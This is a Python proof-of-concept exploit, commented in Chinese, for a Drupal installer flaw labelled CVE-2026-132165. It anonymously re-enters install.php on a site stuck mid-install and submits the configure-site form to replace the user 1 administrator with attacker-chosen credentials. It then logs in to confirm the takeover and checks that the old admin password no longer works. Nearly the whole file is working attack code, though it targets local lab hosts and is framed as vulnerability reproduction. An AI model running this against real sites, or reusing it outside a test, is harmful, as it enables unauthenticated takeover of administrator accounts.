#!/usr/bin/env python3
"""CVE-2026-132165 (SA-CORE-2026-017, "Fail2Install") 复现 PoC。

Drupal 安装器在 install.php 里判断「站点装没装过」时，把数据库校验失败
当成「数据库是好的、但表还没建」的证据（CWE-636 Not Failing Securely）。
只要 state 里的 install_task 不是 'done'，匿名请求就能重新进入安装流程，
走完 configure-site 表单即可替换 user 1 —— 不需要任何凭据。

用法：
    python3 poc.py --target http://127.0.0.1:32778
    python3 poc.py --target http://127.0.0.1:32779 --patched   # 补丁版对照

最后一行输出 REPRO_VERDICT: PASS|FAIL <证据>。

诚实边界（务必先读）：
  本 PoC 要求目标处于「安装状态卡死」——即站点已安装但 install_task≠done。
  这个前提在镜像里由 LAB_MODE=stuck 预置，**不是本脚本制造出来的**。
  在野利用制造该前提的做法是让数据库在校验时临时不可达（资源耗尽竞态），
  本脚本不含那一段；它只证明「前提成立后，接管是匿名的、可靠的」。
"""

import argparse
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

MARKER_SITE = "PWNED_BY_CVE_2026_132165"
NEW_USER = "cve132165"
NEW_PASS = "Pwn3d!Passw0rd!"
NEW_MAIL = "attacker@evil.test"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http(url, *, method="GET", data=None, cookie=None, timeout=30):
    """返回 (status, body, headers)。不抛异常，方便断言。"""
    opener = urllib.request.build_opener(NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    if cookie:
        req.add_header("Cookie", cookie)
    req.add_header("User-Agent", "cve-2026-132165-lab/1.0")
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), r.headers
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
        e.close()
        return e.code, body, e.headers
    except Exception as e:  # noqa: BLE001
        return 0, f"<request failed: {e}>", {}


def form_value(html, name):
    m = re.search(r'name="%s"\s+value="([^"]*)"' % re.escape(name), html)
    return m.group(1) if m else None


def page_text(html):
    t = re.sub(r"<script.*?</script>", " ", html, flags=re.S | re.I)
    t = re.sub(r"<style.*?</style>", " ", t, flags=re.S | re.I)
    t = re.sub(r"<[^>]+>", " ", t)
    import html as _h
    return re.sub(r"\s+", " ", _h.unescape(t)).strip()


def banner(step, msg):
    print(f"\n=== [{step}] {msg} ===")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port")
    ap.add_argument("--patched", action="store_true",
                    help="目标是补丁版(11.3.22)，期望接管失败")
    ap.add_argument("--admin-check", default="admin",
                    help="预期被替换的原始管理员用户名，仅用于报告")
    args = ap.parse_args()
    base = args.target.rstrip("/")
    inst = base + "/core/install.php?langcode=en&profile=standard"

    # ── 步骤 1：匿名访问安装器 ────────────────────────────────────────
    banner(1, "匿名访问 /core/install.php（不带任何凭据）")
    st, body, hdrs = http(inst)
    text = page_text(body)
    print(f"HTTP {st}")
    print(f"  页面: {text[:160]}")
    cookies = hdrs.get("Set-Cookie", "")
    cookie = cookies.split(";")[0] if cookies else None

    already = "already installed" in text.lower()
    is_config = 'name="site_name"' in body and "Configure site" in text

    if already:
        # 正常站点 / 补丁版走到这里
        if args.patched:
            print("\n[+] 补丁版正确拒绝重装（install_time 已记录 → 抛已安装）")
            print(f"REPRO_VERDICT: PASS 补丁版拒绝了同一请求：{text[:80]}")
            return 0
        print("\n[-] 目标拒绝了重装：说明站点处于正常状态（install_task=done）")
        print("    这不是漏洞不成立，而是前提未满足。")
        print("REPRO_VERDICT: FAIL 目标未处于卡死安装状态，"
              "请用 LAB_MODE=stuck 启动或先植入状态")
        return 1

    if not is_config:
        print("\n[-] 没有直接拿到 Configure site 表单，先跟随安装流程…")
        # 有的情况会先落到语言/概要选择页，再 GET 一次即可
        st2, body2, hdrs2 = http(inst, cookie=cookie)
        c2 = hdrs2.get("Set-Cookie", "")
        if c2:
            cookie = c2.split(";")[0]
        text = page_text(body2)
        is_config = 'name="site_name"' in body2
        print(f"  重试: HTTP {st2} / Configure site 表单 = {is_config}")
        if not is_config:
            print(f"REPRO_VERDICT: FAIL 安装器未交出 configure-site 表单：{text[:120]}")
            return 1

    # ── 步骤 2：确认这是 configure-site 表单 ─────────────────────────
    banner(2, "确认拿到 configure-site 表单（替换 user 1 的落点）")
    build_id = form_value(body, "form_build_id")
    print(f"  form_id      = install_configure_form")
    print(f"  form_build_id= {build_id}")
    if not build_id:
        print("REPRO_VERDICT: FAIL 表单缺少 form_build_id，无法提交")
        return 1
    print("  → 匿名请求进入安装流程成功（漏洞前提成立）")

    # ── 步骤 3：提交接管表单 ─────────────────────────────────────────
    banner(3, f"提交 configure-site，把 user 1 换成 {NEW_USER}")
    payload = urllib.parse.urlencode({
        "site_name": MARKER_SITE,
        "site_mail": NEW_MAIL,
        "account[name]": NEW_USER,
        "account[mail]": NEW_MAIL,
        "account[pass][pass1]": NEW_PASS,
        "account[pass][pass2]": NEW_PASS,
        "date_default_timezone": "UTC",
        "enable_update_status_module": "1",
        "form_id": "install_configure_form",
        "form_build_id": build_id,
        "op": "Save and continue",
    }).encode()
    st3, body3, hdrs3 = http(inst, method="POST", data=payload, cookie=cookie)
    loc = hdrs3.get("Location", "") if hasattr(hdrs3, "get") else ""
    print(f"HTTP {st3}  Location={loc}")
    if st3 not in (302, 303):
        print(f"  响应: {page_text(body3)[:200]}")
        print(f"REPRO_VERDICT: FAIL 表单提交未被接受（HTTP {st3}）")
        return 1

    # ── 步骤 4：用新凭据真的登录（不能只看表单提交成功）──────────────
    banner(4, "用新账号真的登录一次（断言证据，不看状态码）")
    st4, body4, hdrs4 = http(base + "/user/login")
    lb = form_value(body4, "form_build_id")
    lc = hdrs4.get("Set-Cookie", "")
    lcookie = lc.split(";")[0] if lc else None
    login_data = urllib.parse.urlencode({
        "name": NEW_USER,
        "pass": NEW_PASS,
        "form_id": "user_login_form",
        "form_build_id": lb or "",
        "op": "Log in",
    }).encode()
    st5, body5, hdrs5 = http(base + "/user/login", method="POST",
                             data=login_data, cookie=lcookie)
    newloc = hdrs5.get("Location", "") if hasattr(hdrs5, "get") else ""
    print(f"登录 POST HTTP {st5}  Location={newloc}")

    # 登录成功的判据：拿响应 cookie 去访问 /user/1，看到账号编辑页
    setc = hdrs5.get("Set-Cookie", "") if hasattr(hdrs5, "get") else ""
    sess = setc.split(";")[0] if setc else (lcookie or "")
    u1 = base + "/user/1"
    st6, body6, _ = http(u1, cookie=sess)
    t6 = page_text(body6)
    logged_in = (NEW_USER in t6 and
                 ("Edit" in t6 or "edit" in t6 or "Member for" in t6))
    print(f"GET /user/1 HTTP {st6}  已登录={logged_in}")
    print(f"  页面片段: {t6[:200]}")

    # ── 步骤 5：对照组，旧凭据应当失效 ───────────────────────────────
    banner(5, f"对照组：旧管理员 {args.admin_check} / admin 应当登不上")
    st7, body7, hdrs7 = http(base + "/user/login")
    lb2 = form_value(body7, "form_build_id")
    old_data = urllib.parse.urlencode({
        "name": args.admin_check,
        "pass": "admin",
        "form_id": "user_login_form",
        "form_build_id": lb2 or "",
        "op": "Log in",
    }).encode()
    st8, _, hdrs8 = http(base + "/user/login", method="POST", data=old_data)
    oldloc = hdrs8.get("Location", "") if hasattr(hdrs8, "get") else ""
    old_denied = not oldloc.startswith(base + "/user/")
    print(f"旧账号登录 HTTP {st8}  Location={oldloc}  被拒={old_denied}")

    # ── 结论 ─────────────────────────────────────────────────────────
    print()
    if logged_in and not old_denied:
        print("REPRO_VERDICT: FAIL 新旧凭据都能用，无法证明是接管")
        return 1
    if logged_in:
        print(f"REPRO_VERDICT: PASS 匿名把 user 1 换成 {NEW_USER} 并成功登录，"
              f"旧口令失效")
        return 0
    print(f"REPRO_VERDICT: FAIL 表单被接受但新账号登不上（HTTP {st6}）")
    return 1


if __name__ == "__main__":
    sys.exit(main())
